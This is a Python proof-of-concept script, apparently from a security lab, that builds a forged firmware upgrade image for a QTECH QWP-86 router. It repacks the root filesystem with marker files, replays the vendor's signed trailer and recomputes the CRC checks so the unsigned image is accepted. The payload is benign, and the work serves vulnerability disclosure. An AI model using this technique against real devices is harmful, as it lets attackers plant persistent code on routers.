#!/usr/bin/env python3
"""Build an attacker-style sysupgrade image for QTECH QWP-86 (B16-12) from the vendor image.

The vendor image is a tar (sysupgrade-qtech_qwp-86/{CONTROL,kernel,root}) followed by the
fwtool metadata JSON, its usign signature and the ucert blob.  This script replaces the
`root` member (SquashFS) by a repacked copy that carries two harmless marker files, pads the
tar to the vendor payload length and replays the vendor's original trailer byte for byte.
Nothing is signed with a vendor key: the ucert signature therefore no longer matches the
payload.  Used only inside the QEMU lab (poc/emu/).

usage: make_forged_image.py <vendor.bin> <extracted_rootfs> <unsquashfs_dir> <work_dir> <out.bin>
"""
import hashlib
import re
import struct
import zlib
import io
import os
import shutil
import subprocess
import sys
import tarfile
import time

vendor, rootfs, sq_tools, work, out = sys.argv[1:6]
os.environ['PATH'] = sq_tools + ':' + os.environ['PATH']

d = open(vendor, 'rb').read()
json_off = d.find(b'{  "metadata_version"')
assert json_off > 0 and d[json_off - 1] == 0, 'unexpected image layout'
trailer = d[json_off:]
print('vendor size', len(d), 'payload length', json_off, 'trailer bytes', len(trailer))
with tarfile.open(fileobj=io.BytesIO(d), mode='r:') as t:
    members = {m.name: m for m in t.getmembers()}
    kernel = t.extractfile('sysupgrade-qtech_qwp-86/kernel').read()
    control = t.extractfile('sysupgrade-qtech_qwp-86/CONTROL').read()
assert len(kernel) == members['sysupgrade-qtech_qwp-86/kernel'].size

# 1. patched copy of the extracted rootfs (the pristine copy stays untouched)
poc = os.path.join(work, 'rootfs_poc')
if os.path.isdir(poc):
    shutil.rmtree(poc)
subprocess.run(['cp', '-a', rootfs, poc], check=True)
with open(os.path.join(poc, 'etc/rc.local'), 'a') as f:
    f.write('\n# PoC marker: code added by the attacker-built image\n'
            'echo FORGED-IMAGE-BOOTED > /tmp/poc_backdrop\n')
with open(os.path.join(poc, 'www/poc-marker.txt'), 'w') as f:
    f.write('B16-12 forged image marker\n')

# 2. repack SquashFS with the vendor layout (xz, 256 KiB blocks, no xattrs, root owned)
root_img = os.path.join(work, 'root.poc.sqfs')
if os.path.exists(root_img):
    os.remove(root_img)
subprocess.run(['mksquashfs', poc, root_img, '-b', '262144', '-comp', 'xz', '-no-xattrs',
                '-all-root', '-noappend', '-no-fragments', '-no-progress', '-processors', '4',
                '-p', 'dev/console c 600 0 0 5 1'], check=True,
               stdout=subprocess.DEVNULL, stderr=subprocess.STDOUT)

# 3. tar payload with the same member names as the vendor image
mtime = members['sysupgrade-qtech_qwp-86/root'].mtime
buf = io.BytesIO()


def add(tf, name, size, mode, kind, data=None):
    ti = tarfile.TarInfo(name)
    ti.size, ti.mode, ti.mtime, ti.type = size, mode, mtime, kind
    ti.uid = ti.gid = 0
    ti.uname = ti.gname = ''
    tf.addfile(ti, io.BytesIO(data) if data is not None else None)


with tarfile.open(fileobj=buf, mode='w', format=tarfile.GNU_FORMAT) as tf:
    add(tf, 'sysupgrade-qtech_qwp-86', 0, 0o755, tarfile.DIRTYPE)
    add(tf, 'sysupgrade-qtech_qwp-86/CONTROL', len(control), 0o644, tarfile.REGTYPE, control)
    add(tf, 'sysupgrade-qtech_qwp-86/kernel', len(kernel), 0o644, tarfile.REGTYPE, kernel)
    add(tf, 'sysupgrade-qtech_qwp-86/root', os.path.getsize(root_img), 0o644, tarfile.REGTYPE,
        open(root_img, 'rb').read())
payload = buf.getvalue() + b'\0' * (-len(buf.getvalue()) % 512)

# The trailer (metadata JSON + usign signature + ucert) is replayed unchanged; fwtool locates
# it from the end of the file, so the payload does not need the vendor length.
forged = bytearray(payload + trailer)


def fwtool_crc(data):
    # fwtool: running crc32() initialised with 0 and no final inversion (see 0x401438 in the
    # aarch64 binary), i.e. the zlib value with the final XOR undone. Plain CRC-32 only.
    return zlib.crc32(data) ^ 0xffffffff


def refix(forged):
    """Recompute the two 16-byte trailer CRCs (magic FWx0, crc32, type, pad, length)."""
    offs = [m.start() for m in re.finditer(b'FWx0', forged)]
    assert len(offs) == 2, offs
    for off in offs:
        struct.pack_into('>I', forged, off + 4, fwtool_crc(bytes(forged[:off])))


def check(d):
    """True when all FWx0 headers of image d carry the CRC of the preceding bytes."""
    offs = [m.start() for m in re.finditer(b'FWx0', d)]
    return [struct.unpack_from('>I', d, o + 4)[0] for o in offs] == \
        [fwtool_crc(d[:o]) for o in offs]


assert check(d), 'vendor image CRC model mismatch'
refix(forged)
assert check(bytes(forged))
forged = bytes(forged)
open(out, 'wb').write(forged)
print('forged size', len(forged), 'sha256', hashlib.sha256(forged).hexdigest())
print('md5', hashlib.md5(forged).hexdigest())
print('payload sha256 vendor', hashlib.sha256(d[:json_off]).hexdigest())
print('payload sha256 forged', hashlib.sha256(payload).hexdigest())
shutil.rmtree(poc)
os.remove(root_img)
